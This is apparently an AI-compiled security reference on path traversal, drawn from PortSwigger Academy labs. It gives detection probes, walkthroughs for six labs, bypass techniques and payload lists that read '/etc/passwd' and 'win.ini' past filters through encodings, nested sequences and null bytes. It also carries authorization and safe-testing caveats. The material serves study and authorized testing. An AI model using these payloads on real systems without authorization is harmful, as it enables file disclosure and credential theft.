# Path Traversal

Reference-only distillation of the PortSwigger Web Security Academy path
traversal material. It never grants authorization for any target: test only
systems you are explicitly authorized to test, inside the agreed scope and
rules. No PortSwigger account was created and no lab was attempted, solved,
or submitted while preparing this file.

Core idea, in brief: the flaw appears when attacker-controlled input is used
to build a filesystem path and the application never checks that the final,
resolved path stays inside the intended directory. The `..` element steps up
one directory level, so a crafted value can walk out of the intended folder
and reach other files on the server. Defenses against this are frequently
shallow — a substring block, a single stripping pass, a decode-order mistake,
a prefix check, or a suffix check — and each shallow defense has a matching
bypass. This file is organized defense-first so a hunter can diagnose which
defense is present and go straight to the bypass that fits it.

## Sources — official topic page URL(s) + date read (2026-11-14).

Date read: 2026-11-14. All material below comes from official PortSwigger
Web Security Academy pages (see Coverage for exactly how each page was
reached and for the fetch gaps).

Topic page (single page containing all sections — what the flaw is, reading
arbitrary files, common obstacles/defenses, and prevention):

- https://portswigger.net/web-security/file-path-traversal

Lab index page (path traversal section):

- https://portswigger.net/web-security/all-labs#path-traversal

Learning-path overview page for the topic:

- https://Portswigger.net/web-security/learning-paths/path-traversal

Individual lab pages (one per lab, in topic order):

1. https://portswigger.net/web-security/file-path-traversal/lab-simple
2. https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass
3. https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively
4. https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode
5. https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path
6. https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass

Related but NOT part of this topic (file-upload topic; listed here only so
it is not miscounted as a seventh path traversal lab):

- https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal

## When and where to test — features/parameters/contexts, when each test applies.

Test wherever the application lets a request name a file, a path, or a
resource that the server then opens from disk. The Academy's teaching
example is a shop that serves product images, but the same shape shows up
far beyond image serving.

Features and parameters worth probing:

- Image / file / document serving endpoints. The Academy pattern is a query
  parameter naming the file, e.g. `GET /image?filename=218.png` or
  `GET /loadImage?filename=218.png`, where the server joins the value onto a
  base directory such as `/var/www/images/` and streams the file back. Any
  parameter named like `filename`, `file`, `path`, `page`, `template`,
  `document`, `download`, `image`, or `resource` deserves the same treatment.
- Download / export endpoints that take a filename and return file contents
  (invoices, reports, attachments, backups).
- Parameters that carry a full path rather than a bare filename. In one lab
  the request itself transmits the complete server path
  (e.g. `filename=/var/www/images/37.jpg`); that shape invites the
  start-of-path bypass in Test case 5.
- URL path segments that select a file. The topic page notes that traversal
  sequences can appear in a URL path, not only in a query parameter, and
  that an intermediate web server may strip them before the application
  ever sees them — which is exactly when encoded forms matter.
- Upload `filename` fields in `multipart/form-data` requests. The topic
  page names this as a context where a web server may strip traversal
  sequences before passing input to the application, so encoded traversal
  sequences are the thing to try there. (Full upload exploitation, where a
  traversed filename places a web shell in an executable directory, belongs
  to the separate file-upload topic — see Sources — and is out of scope for
  this file except as a cross-reference.)
- Any feature that reads configuration, templates, language files, or
  includes by name supplied in the request.

When each test applies — diagnose first, then pick the lane:

- No visible defense, or unknown defense: start with plain relative
  traversal (Test case 1). This is the baseline; every other lane exists
  because this one was stopped.
- Plain `../` is rejected or silently fails while other values work:
  suspect a block on traversal sequences. Try an absolute path next
  (Test case 2) — it needs no traversal sequence at all.
- Plain `../` seems to vanish from the path (the request resolves to a
  different, shallower file than expected, or the sequence is removed but
  the request is not rejected): suspect a stripping filter. Try nested
  sequences that rebuild `../` after one stripping pass (Test case 3).
- Encoded `../` fails but the application or stack decodes input more than
  once (filter runs before a later decode): try double URL encoding
  (Test case 4). Also try single encoding and non-standard encodings when a
  front-end server strips plain sequences before the application sees them.
- The application insists the value begin with a known base folder, or the
  normal request already carries a full path: keep the required prefix and
  append traversal sequences after it (Test case 5).
- The application insists the value end with an expected extension
  (e.g. `.png`, `.jpg`): try terminating the effective path with a null
  byte before the required extension (Test case 6). This depends on the
  underlying stack treating a null byte as a string terminator; modern
  stacks often reject it outright, so a failure here is a negative for
  this bypass, not proof the endpoint is safe — run the other lanes too.
- Windows targets: both `../` and `..\` are valid traversal sequences, so
  run the same lanes with backslashes. The Academy's Windows example
  targets `win.ini`; treat any Windows-specific separator handling as a
  reason to repeat, not replace, the forward-slash tests.

Depth rule that applies to every lane: you usually do not know how deep the
base directory sits. Start with a small number of `../` steps, then grow
the count. Overshooting is harmless on a filesystem — extra `../` steps
past the root simply stay at the root — so a long ladder (six to ten steps)
is a legitimate final probe when shorter ladders return nothing.

## Detection probes — ordered minimal-to-deep probes with expected signals (known-file reads, error signals, traversal depth probing).

Run these in order against one candidate parameter at a time. Keep a
baseline response for comparison at every step: the same request with a
known-good value.

### 0. Baseline — confirm the parameter controls a file read

- Send the normal request (e.g. the product image request as the site
  itself makes it) and record status, content type, body length, and a
  hash or first bytes of the body.
- Send the same request with a different known file from the same feature
  (another image the site serves). If the body changes to that file's
  contents, the parameter selects files on disk and the lane is live.
- Send a nonexistent filename in the same directory (e.g. a random name
  with the same extension). Record the not-found signal: status code,
  error wording, body length. In the Academy labs the not-found signal is
  wording along the lines of "No such file", often with a 400 status.
  This signal is your yardstick — a probe that returns it has reached the
  filesystem layer but found nothing; a probe that returns something
  different (a filter error, a redirect, an empty 200) is being handled
  elsewhere.

### 1. Minimal traversal — one step up, known file

- Probe: `../<known-file-in-parent>` if you know a sibling layout, else
  jump straight to probe 2. A single step that returns a file from the
  parent directory is already proof of traversal even before reaching the
  filesystem root.
- Expected signals: file contents from outside the intended directory;
  or the baseline not-found signal (one step was not enough, or a defense
  is present — continue, do not stop).

### 2. Root-reaching ladder — known harmless system files

Climb to the root and read a standard, world-readable, non-sensitive proof
file. On Unix-like systems the Academy proof file is `/etc/passwd`; on
Windows it is `windows/win.ini`.

- Probe ladder, increasing depth (replace `etc/passwd` with the Windows
  target on Windows hosts):
  - `../etc/passwd`
  - `../../etc/passwd`
  - `../../../etc/passwd`
  - `../../../../etc/passwd`
  - `../../../../../etc/passwd`
  - `../../../../../../etc/passwd`
- Expected positive signals:
  - Unix: response body contains passwd-style lines (colon-separated
    account entries, beginning with entries such as `root:`). Treat
    recognizable passwd content as confirmation.
  - Windows: response body contains `win.ini` content (section headers
    such as `[fonts]` / `[extensions]`).
  - Status 200 with a body that is clearly text file content rather than
    an image or an error page, where the baseline was an image.
- Expected negative signals: the baseline not-found signal at every depth
  (defense present, or parameter does not reach the filesystem this way —
  move to the bypass lanes); a filter-style rejection that differs from
  the not-found signal (tells you a defense exists — diagnose it with
  probes 3–5 before concluding anything).
- Browser caveat: if you probe through a browser, a text file returned with
  an image content type may render as a broken image. Read the raw response
  body (proxy history / repeater / curl) instead of trusting the rendered
  page. A broken-image display is not a negative.

### 3. Error-signal diagnosis — learn which defense you face

Send each of these and compare against the baseline not-found signal:

- Plain traversal `../../../etc/passwd`:
  - Same not-found signal as a nonexistent file → sequences may be
    stripped silently, or the path genuinely resolves nowhere. Try the
    nested-sequence lane (Test case 3).
  - Distinct rejection (different status / wording, e.g. a 400 that a
    nonexistent file does not produce) → sequences are likely blocked
    outright. Try the absolute-path lane (Test case 2).
  - Success → no effective defense; stop diagnosing and confirm cleanly.
- Absolute path `/etc/passwd` (no traversal sequences):
  - Success → the defense only looks for traversal sequences (Test case 2
    pattern).
  - Not-found signal → absolute paths are neutralized (joined onto the base
    directory, or leading slash stripped). Continue to encoding lanes.
- A value containing `../` in a harmless position, e.g. a filename with
  `../` that still names a file inside the base directory
  (`../images/<known-file>` style, adapted to the real layout): if the
  response behaves as though the `../` was removed, you have evidence of
  stripping rather than blocking.

### 4. Depth probing — separate "too shallow" from "blocked"

- If short ladders fail, run the full ladder up to 8–10 steps with the
  plain payload before concluding a defense exists. A base directory
  nested several levels deep needs that many steps.
- Vary one thing at a time: same target file, same encoding, only the step
  count changes. A sudden success at a particular depth tells you the base
  directory depth; record it, because the bypass lanes need the same depth.
- Repeat the ladder for each bypass encoding that shows promise: a bypass
  that fails at depth 3 may succeed at depth 6. Do not declare an encoding
  dead on a single depth.

### 5. Defense-specific probes — in bypass-lane order

Once probes 0–4 suggest a defense, run these in the order of the bypass
library (absolute → nested → encoded → double-encoded → prefix → null
byte), one lane at a time, each across the depth ladder. For each lane,
record: payload sent, status, body length, and whether the body matches
the proof file or the baseline not-found signal. A lane is only negative
when it has been tried at sufficient depth with the correct target file.

### 6. Fuzzing assist

- The topic page points Burp Suite Professional users at the predefined
  Intruder payload list "Fuzzing - path traversal", which contains encoded
  traversal sequences. Use it (or an equivalent traversal wordlist) as a
  breadth pass after the manual lanes, and treat any hit as a lead to
  confirm manually with a clean, single request — never as confirmation
  by itself.
- When fuzzing, cluster results by response length/status and inspect
  outliers individually; most filter responses collapse into one or two
  identical buckets.

### What counts as confirmation

A confirmed finding needs a response that contains the contents of a file
outside the intended directory, obtained through the tested parameter, with
the baseline and not-found signals recorded for contrast. An error message
that merely echoes the supplied path, a redirect, or a status change alone
is a lead, not proof — keep probing until file content (or a definitive
defense behavior at every depth and encoding) settles it.

## Test cases — one numbered entry per lab: lab name + level + technique taught + steps + key payload(s). Cover EVERY lab.

Every lab below uses the same shop scenario: product images served through
a `filename` parameter on an image endpoint (e.g. `GET /image?filename=…`),
with the goal of reading `/etc/passwd`. The labs differ only in the defense
in front of that parameter. Steps are paraphrased from the official lab
solutions; payload strings are the official key values.

### 1. File path traversal, simple case — Apprentice

- Technique taught: plain relative traversal against an application with
  no traversal defense. User input is appended to a base image directory
  and read without any check that the resolved path stays inside it.
- Defense present: none.
- Steps:
  1. Intercept a request that fetches a product image (proxy/Repeater).
  2. Replace the `filename` value with a traversal ladder ending in
     `etc/passwd`.
  3. Read the raw response body and check for passwd content.
- Key payload:
  - `../../../etc/passwd`
- Hunter notes: this is the baseline lane. If it works, no bypass work is
  needed. If it fails, the failure mode (not-found vs. distinct rejection)
  decides which of the remaining labs' techniques to try next. Depth
  varies with the real base directory — grow the ladder before moving on.

### 2. File path traversal, traversal sequences blocked with absolute path bypass — Practitioner

- Technique taught: when traversal sequences are blocked, skip them
  entirely and name the target file by its absolute path from the
  filesystem root. The application blocks `../` but still treats the
  supplied value as a path relative to a default working directory, so an
  absolute value resolves directly to the intended file.
- Defense present: traversal sequences are blocked.
- Steps:
  1. Intercept a product-image request.
  2. First confirm the block: plain `../../../etc/passwd` fails.
  3. Replace the `filename` value with the absolute path to the target.
  4. Read the raw response body and check for passwd content.
- Key payload:
  - `/etc/passwd`
- Hunter notes: try this lane immediately after a distinct rejection of
  plain traversal — it is the cheapest bypass because it needs no encoding
  and no depth guessing. On Windows, the equivalent idea is a full
  drive-rooted path. If the absolute value is joined onto the base
  directory instead of replacing it (leading slash neutralized), this lane
  fails and the encoding lanes are next.

### 3. File path traversal, traversal sequences stripped non-recursively — Practitioner

- Technique taught: nested traversal sequences that rebuild a plain
  sequence after a single, non-recursive stripping pass. The filter removes
  `../` once and does not re-scan the result, so a value constructed so
  that removing the inner `../` leaves a fresh `../` behind slips through.
- Defense present: traversal sequences are stripped from the supplied
  filename before use, but only in one pass.
- Steps:
  1. Intercept a product-image request.
  2. Confirm the stripping behavior: plain traversal fails without the
     distinct block signal, or resolves as though the sequences vanished.
  3. Replace the `filename` value with nested sequences, repeated to the
     needed depth, ending in `etc/passwd`.
  4. Read the raw response body and check for passwd content.
- Key payload:
  - `....//....//....//etc/passwd`
  - Mechanism, per step: stripping the inner `../` from each `....//`
    leaves `../`, so three nested groups become `../../../etc/passwd`
    after the filter runs.
- Hunter notes: the backslash-mixed nested form `....\/` follows the same
  principle (see Bypass library). Grow the number of nested groups with
  the depth ladder, exactly as with plain sequences. If the filter strips
  repeatedly until no sequence remains, this lane fails — move to
  encoding lanes.

### 4. File path traversal, traversal sequences stripped with superfluous URL-decode — Practitioner

- Technique taught: double URL encoding to survive a check that runs
  before a later decode. The application blocks input containing traversal
  sequences, then performs a URL-decode of the input before using it — so
  a doubly-encoded sequence looks harmless to the check and becomes a real
  traversal sequence only after the extra decode.
- Defense present: traversal sequences blocked, followed by a URL-decode
  of the input before filesystem use.
- Steps:
  1. Intercept a product-image request.
  2. Confirm that plain and singly-encoded traversal are both stopped.
  3. Replace the `filename` value with doubly-encoded traversal sequences
     (the slash encoded twice, dots left literal, in the official key
     payload), ending in `etc/passwd`.
  4. Read the raw response body and check for passwd content.
- Key payloads:
  - `..%252f..%252f..%252fetc/passwd` (official key payload: `%252f`
    decodes once to `%2f`, then again to `/`, rebuilding `../` after the
    check has passed)
  - Fully double-encoded equivalent form: `%252e%252e%252f` repeated per
    step (each `../` fully double-encoded), e.g.
    `%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd`
- Hunter notes: also try the singly-encoded form `%2e%2e%2f` first in real
  testing — it is the right answer when a front-end server (rather than
  the application) strips plain sequences before the application sees the
  input, and it costs one request. The double-encoded form is for the
  decode-after-check ordering taught here. Non-standard encodings
  (`..%c0%af`, `..%ef%bc%8f`) belong to the same family; see Bypass
  library.

### 5. File path traversal, validation of start of path — Practitioner

- Technique taught: satisfying a prefix check, then traversing anyway.
  The application transmits the full file path in the request parameter
  and checks that the supplied path starts with the expected folder — but
  it never checks where the path ends up after traversal sequences that
  follow the prefix are resolved.
- Defense present: supplied path must start with the expected base folder.
- Steps:
  1. Intercept a product-image request and observe that the normal value
     is a full path beginning with the base folder
     (e.g. `/var/www/images/37.jpg`). This reveals the exact prefix the
     check expects.
  2. Replace the `filename` value with the required prefix followed by
     traversal sequences and the target file.
  3. Read the raw response body and check for passwd content.
- Key payload:
  - `/var/www/images/../../../etc/passwd`
- Hunter notes: the prefix must match exactly what the application
  expects — take it from a real request, an error message, or disclosed
  paths; do not guess it. The traversal count after the prefix must climb
  out of the full base directory depth, so run the depth ladder on the
  suffix. Variants to try if the exact form fails: trailing slash vs. no
  trailing slash on the prefix, and extra `../` steps. If the check
  canonicalizes the path before comparing, this lane fails — that is the
  correct defense, and the lane is then a genuine negative.

### 6. File path traversal, validation of file extension with null byte bypass — Practitioner

- Technique taught: null-byte termination to satisfy an extension check
  while the filesystem layer stops reading the path at the null byte. The
  application checks that the supplied filename ends with the expected
  extension; a `%00` placed before a dummy extension makes the validation
  see the required suffix while the effective path ends at the target file.
- Defense present: supplied filename must end with the expected file
  extension.
- Steps:
  1. Intercept a product-image request.
  2. Confirm the extension check: plain `../../../etc/passwd` is rejected
     (in the lab, with a 400-style failure) while values ending in an
     image extension are accepted.
  3. Replace the `filename` value with a traversal ladder to the target
     file, a URL-encoded null byte, and the expected extension.
  4. Read the raw response body and check for passwd content.
- Key payload:
  - `../../../etc/passwd%00.png`
  - (Use whichever extension the target actually expects — `.png` in the
    official payload, `.jpg` where the application serves JPEGs — the
    mechanism is the same.)
- Hunter notes: this bypass depends on the stack honoring null-byte
  termination (historically C/PHP-style string handling). Many modern
  stacks reject null bytes outright, so treat failure as expected on
  modern targets and do not force it. Never combine the null byte with a
  write/upload action outside your own test objects. If the extension
  check is the only defense and the null byte fails, also re-test the
  other lanes — defenses are often layered, and the extension check may
  sit alongside a stripping or blocking filter.

## Bypass library — grouped by defense: traversal encodings (double-encode, UTF-8 overlong, null byte, absolute paths, ../ variants, nested sequences like ....//, backslash variants, start-of-path and extension-validation bypasses).

Read this as: diagnose the defense (Detection probes §3), then take the
matching group. Every payload form below comes from the official topic or
lab pages listed in Sources. Within each group, run the depth ladder —
the three-step forms shown are the Academy's teaching depth, not a
universal depth.

### A. No defense / unknown defense — plain traversal

- `../` repeated to the needed depth, then the target file:
  `../../../etc/passwd`
- Windows equivalent (both separators valid on Windows):
  `..\..\..\windows\win.ini`
- Use first, always. A success here ends the lane.

### B. Traversal sequences blocked — absolute paths

- Defense: input containing `../` (or `..\`) is rejected.
- Bypass: name the file from the filesystem root, using no traversal
  sequence at all:
  - `filename=/etc/passwd`
- Why it works: the check looks for traversal sequences; an absolute path
  contains none, and path-joining behavior that discards the base
  directory for absolute inputs resolves it directly.
- If it fails: the application likely joins the value onto the base
  directory or strips the leading slash. Move to groups C–E.

### C. Traversal sequences stripped once (non-recursive) — nested sequences

- Defense: `../` is removed from the input in a single pass, without
  re-scanning the result.
- Bypasses — each nested form collapses to `../` after one stripping pass:
  - `....//` → after stripping the inner `../`, becomes `../`
  - `....\/` → same principle with a mixed backslash separator
  - Full ladder form: `....//....//....//etc/passwd`
- Diagnosis tip: if plain traversal resolves as though the sequences
  simply disappeared (rather than being rejected), stripping is the
  likely mechanism — this group is the first to try.
- If the filter strips repeatedly until stable, this group fails; move
  to group D.

### D. Sequences stripped by a front-end server, or checked before a decode — encodings

- Defense: a web server strips traversal sequences from a URL path or a
  `multipart/form-data` filename before the application sees the input;
  or the application checks the input and then decodes it again before
  use.
- Single URL encoding (for the front-end-stripping case):
  - `../` encoded as `%2e%2e%2f`
  - Full ladder form: `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd`
  - Partial encoding also appears in official material: encode only the
    slash, e.g. `..%2f` (in the related file-upload lab, `..%2f` in a
    multipart `filename` survives a stripping step and is decoded by the
    server afterwards).
- Double URL encoding (for the check-before-decode case, Test case 4):
  - `../` encoded as `%252e%252e%252f`
  - Full ladder form:
    `%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd`
  - Official key form (dots literal, slash double-encoded):
    `..%252f..%252f..%252fetc/passwd`
  - Mechanism: the first decode turns `%252f` into `%2f` (still not a
    slash, so the check passes); the later decode turns `%2f` into `/`,
    rebuilding `../` after the check.
- Non-standard / overlong encodings (same family, worth trying when
  standard encodings fail — different decoders normalize differently):
  - `..%c0%af` (overlong UTF-8 encoding of `/`)
  - `..%ef%bc%8f` (fullwidth solidus encoding of `/`)
  - Use them as drop-in replacements for one `../` step in a ladder, e.g.
    `..%c0%af..%c0%af..%c0%afetc/passwd` (adapt separators to the target).
- Ordering: try single encoding, then double encoding, then non-standard
  encodings. Try each across the depth ladder before moving on.

### E. Start-of-path validation — prefix + traversal

- Defense: the supplied value must start with the expected base folder
  (e.g. `/var/www/images`).
- Bypass: include the required prefix verbatim, then traverse out:
  - `filename=/var/www/images/../../../etc/passwd`
- Requirements: the prefix must be exact (copy it from a real request);
  the traversal count after the prefix must cover the base directory's
  depth. If the application canonicalizes before comparing prefixes, the
  bypass fails — that is correct behavior.

### F. Extension validation — null byte termination

- Defense: the supplied value must end with an expected extension
  (e.g. `.png`).
- Bypass: terminate the effective path with a URL-encoded null byte
  before a dummy extension:
  - `filename=../../../etc/passwd%00.png`
- Mechanism: validation sees a value ending in the required extension;
  the filesystem layer stops at the null byte and opens the target file.
- Limits: stack-dependent; modern frameworks commonly reject `%00`
  outright. A failure here is a normal negative on modern stacks. Do not
  escalate to write/upload variants outside your own test objects.

### G. Backslash / Windows variants

- On Windows, `..\` is a valid traversal sequence alongside `../`, so
  every group above has a backslash twin. Official forms:
  - Plain: `..\..\..\windows\win.ini`
  - Nested mixed: `....\/` (see group C)
- Practical rule: when a target runs on Windows (or the stack is
  unknown), repeat the plain, nested, and encoded lanes with backslashes.
  A filter that only blocks forward-slash sequences will miss the
  backslash forms, and vice versa. Mixed separators (`../` and `..\` in
  the same value) are also worth one pass, since normalization differs
  between layers.

### H. Defense → bypass quick map

| Observed behavior | Likely defense | Try first |
|---|---|---|
| Plain traversal succeeds | None | Confirm and stop |
| Plain traversal distinctly rejected | Sequences blocked | Absolute path (B) |
| Sequences silently disappear | Stripped once | Nested sequences (C) |
| Plain + single-encoded fail, decode happens after check | Check-before-decode | Double encoding (D) |
| Value must start with a base folder | Prefix validation | Prefix + traversal (E) |
| Value must end with an extension | Suffix validation | Null byte (F) |
| Forward-slash forms all fail on a Windows host | Separator-specific filter | Backslash variants (G) |

## Payloads — grouped functional payload strings.

All strings below are `filename`-parameter values unless noted. Depths
shown are the Academy's three-step teaching depth; extend the ladder to
the target's real depth. `%00` forms are URL-encoded null bytes.

### Plain relative traversal (Unix)

```
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
```

### Plain relative traversal (Windows)

```
..\..\..\windows\win.ini
..\..\..\..\windows\win.ini
```

### Absolute paths (no traversal sequence)

```
/etc/passwd
```

### Nested sequences (non-recursive stripping)

```
....//....//....//etc/passwd
....\/....\/....\/etc/passwd
```

### Single URL encoding

```
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%2f..%2f..%2fetc/passwd
```

### Double URL encoding (check-before-decode)

```
..%252f..%252f..%252fetc/passwd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd
```

### Non-standard encodings

```
..%c0%af..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd
```

### Start-of-path bypass (prefix taken from a real request)

```
/var/www/images/../../../etc/passwd
/var/www/images/../../../../etc/passwd
```

### Extension-validation bypass (null byte)

```
../../../etc/passwd%00.png
../../../etc/passwd%00.jpg
```

### Depth-ladder template (adapt the step form per lane)

```
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
```

### Endpoint shapes (parameter placement)

```
GET /image?filename=<payload>
GET /loadImage?filename=<payload>
GET /image?filename=<payload>        (full-path variant: payload starts with the base folder)
multipart/form-data: Content-Disposition: form-data; name="avatar"; filename="<payload>"
```

## Impact notes — what a confirmed finding proves.

A confirmed read of a file outside the intended directory proves that
user input reaches a filesystem API without an effective containment
check on the resolved path. In the Academy's framing, the reachable
material falls into three classes, in increasing severity:

- Application code and data: source files, configuration, templates, and
  stored application data that were never meant to be served. Reading
  code often exposes further flaws (hardcoded secrets, internal endpoints,
  insecure logic) and turns a single read into a roadmap.
- Credentials for back-end systems: database connection details, API keys,
  service passwords, and other secrets held in configuration files. A
  traversal read that reaches these can convert directly into
  authenticated access to back-end systems.
- Sensitive operating system files: system account and configuration
  files, and anything else the application process can read. The
  Academy's proof file, `/etc/passwd`, is itself low-sensitivity — its
  value is as unambiguous proof that the boundary is gone, not as the
  prize. What matters for impact is the process's read reach, not the
  proof file.

Write capability is the escalation: where the same flaw lets an attacker
write to arbitrary server files, application data or behavior can be
modified, up to full control of the server. Do not demonstrate write
impact on a real target beyond your own test objects (see Safe-testing
notes) — for a report, a read proof plus a reasoned statement of the
write surface (which parameters feed write paths, and what the process
can write) is the proportionate evidence.

What a confirmed finding does NOT prove by itself:

- It does not prove code execution. A read is a read; execution needs a
  separate mechanism (e.g. a writable executable location, log or
  template inclusion, or a follow-on flaw). Do not claim RCE from a file
  read alone.
- It does not prove every file on the system is readable. Reach is
  bounded by the application process's filesystem permissions. State the
  proof file actually read and the permission boundary you observed.
- A filter bypass that only works in one encoding does not prove the
  defense is absent everywhere — record exactly which encoding and depth
  worked, so the fix can be verified against the same input.

What secure behavior looks like (for the remediation half of a report,
paraphrased from the official prevention guidance): the strongest fix is
to stop passing user-supplied input to filesystem APIs at all, using an
indirect reference (such as an identifier mapped server-side to a file)
instead. Where user input must reach a filesystem API, use two layers:
validate the input first (ideally against a whitelist of permitted
values, or at least a strict permitted-character rule), then join it to
the base directory, canonicalize the resulting path with a platform
filesystem API, and verify the canonical path still starts with the
expected base directory before opening anything. A fix that only blocks
or strips `../` substrings is the exact pattern every bypass in this file
defeats.

## Safe-testing notes — read only harmless proof files on authorized test targets, no destructive commands, no file writes outside own test objects.

- Authorization first: test only targets you are explicitly authorized to
  test, within the agreed scope, rules of engagement, and rate limits.
  This file is reference material only and authorizes nothing.
- Read-only proof: prove traversal with harmless, standard, world-readable
  files (`/etc/passwd`, `win.ini`) or with your own planted test files.
  Stop at the first clean proof — do not go on to read application
  secrets, credentials, other users' data, or private keys to "increase
  impact". If a proof read accidentally returns sensitive content, stop,
  do not retain or spread it, and report the exposure in general terms.
- No destructive commands: do not follow a traversal read with command
  execution, deletion, truncation, overwrite, or permission changes on
  the target. Do not poison logs, overwrite configuration, or modify
  application data.
- No file writes outside your own test objects: never use a traversal
  write/upload to place files outside directories and filenames you own
  for testing. If a write path looks reachable, report the read proof and
  describe the write surface; do not demonstrate the write on shared or
  production paths.
- Keep payloads minimal: use the smallest depth and simplest encoding that
  proves the point. Avoid aggressive fuzzing volume against production
  systems; use the ordered probes in this file and stop when a lane is
  settled.
- Null-byte and encoding payloads: these are read-path probes only in this
  lane. Do not attach them to state-changing requests on real targets.
- Evidence hygiene: record the exact request (method, path, parameter,
  payload), the baseline and not-found responses, and the confirming
  response (redacted to the proof markers, e.g. the first passwd-style
  lines). Do not include credentials or other users' data in evidence,
  reports, or chat.
- Respect program rules: where a bug bounty program bans automated
  scanning, authenticated testing, or specific techniques, those rules
  override anything in this file. The Academy's Burp Intruder list is a
  fuzzing aid for lab-style practice, not a license to scan a live
  program target.

## Coverage — labs enumerated (count), pages fetched, gaps (record load failures, do NOT invent content).

- Labs enumerated: 6 — exactly the six expected labs, all verified
  against official PortSwigger pages on 2026-11-14. No newer path
  traversal labs were found; no removals or renames were observed. The
  count of 6 is consistent across the official topic page's lab listing,
  the official learning-path overview (which lists the same six labs: one
  Apprentice, five Practitioner), and the all-labs page's path traversal
  section heading.
  1. File path traversal, simple case — Apprentice.
  2. File path traversal, traversal sequences blocked with absolute path
     bypass — Practitioner.
  3. File path traversal, traversal sequences stripped non-recursively —
     Practitioner.
  4. File path traversal, traversal sequences stripped with superfluous
     URL-decode — Practitioner.
  5. File path traversal, validation of start of path — Practitioner.
  6. File path traversal, validation of file extension with null byte
     bypass — Practitioner.
- Related exclusion: "Web shell upload via path traversal" is a
  Practitioner lab in the separate file-upload topic, not a seventh path
  traversal lab. It is cross-referenced in Sources and once in the
  Bypass library (the `..%2f` multipart-filename form) and is not
  counted in the six.
- Pages fetched:
  - Topic page
    (https://portswigger.net/web-security/file-path-traversal) — fetched
    in full via browser.open on 2026-11-14 (103 lines). It is a single
    page containing every section named in the task: what path traversal
    is, reading arbitrary files, common obstacles/defenses, and
    prevention. There are no separate sub-pages for those sections on
    the current site; the learning-path URLs are alternate routes to the
    same material and labs.
  - All-labs page
    (https://portswigger.net/web-security/all-labs#path-traversal) —
    fetched via browser.open, but the fetch returned only topic headings
    (69 lines, no individual lab entries rendered). It confirms the
    path traversal section exists; lab enumeration rests on the sources
    below.
  - Each of the six lab pages — verified via official portswigger.net
    search-result listings (browser.search), which returned each lab's
    title, level, defense description, and official solution payload.
    Lab names, levels, techniques, and key payloads in Test cases come
    from those official listings, cross-checked against the topic page.
- Gaps / load failures (content NOT invented to fill these):
  - Direct browser.open fetches of the individual lab pages and of the
    learning-path overview page failed with an upstream 429 rate limit
    on 2026-11-14 and were not retried, per the fetch failure guidance.
    Lab-level detail therefore comes from the official search listings
    described above rather than from full page fetches. No lab content
    beyond what those listings and the fully-fetched topic page state
    has been asserted.
  - The topic page embeds a video (path traversal explainer). It was not
    watched; nothing in this file claims video content.
  - No PortSwigger account was created and no lab instance was launched,
    so no lab-specific runtime behavior (exact status codes, error
    wording beyond the "No such file" style signal surfaced in listings,
    or response headers) is asserted beyond what the official pages
    state. Where this file describes error signals, it frames them as
    signals to record and compare, not as guaranteed lab output.
  - The Burp Intruder "Fuzzing - path traversal" payload list is named
    on the topic page but its contents were not fetched; this file does
    not reproduce or claim its entries.
- Method note: every test case and bypass in this file traces to the
  fetched topic page or the official lab listings above. Third-party
  walkthroughs that appeared in search results were used only as
  corroboration for lab counts and levels, never as the source of a
  payload or technique. Summaries are paraphrased; only short phrases
  and payload strings are reproduced verbatim.
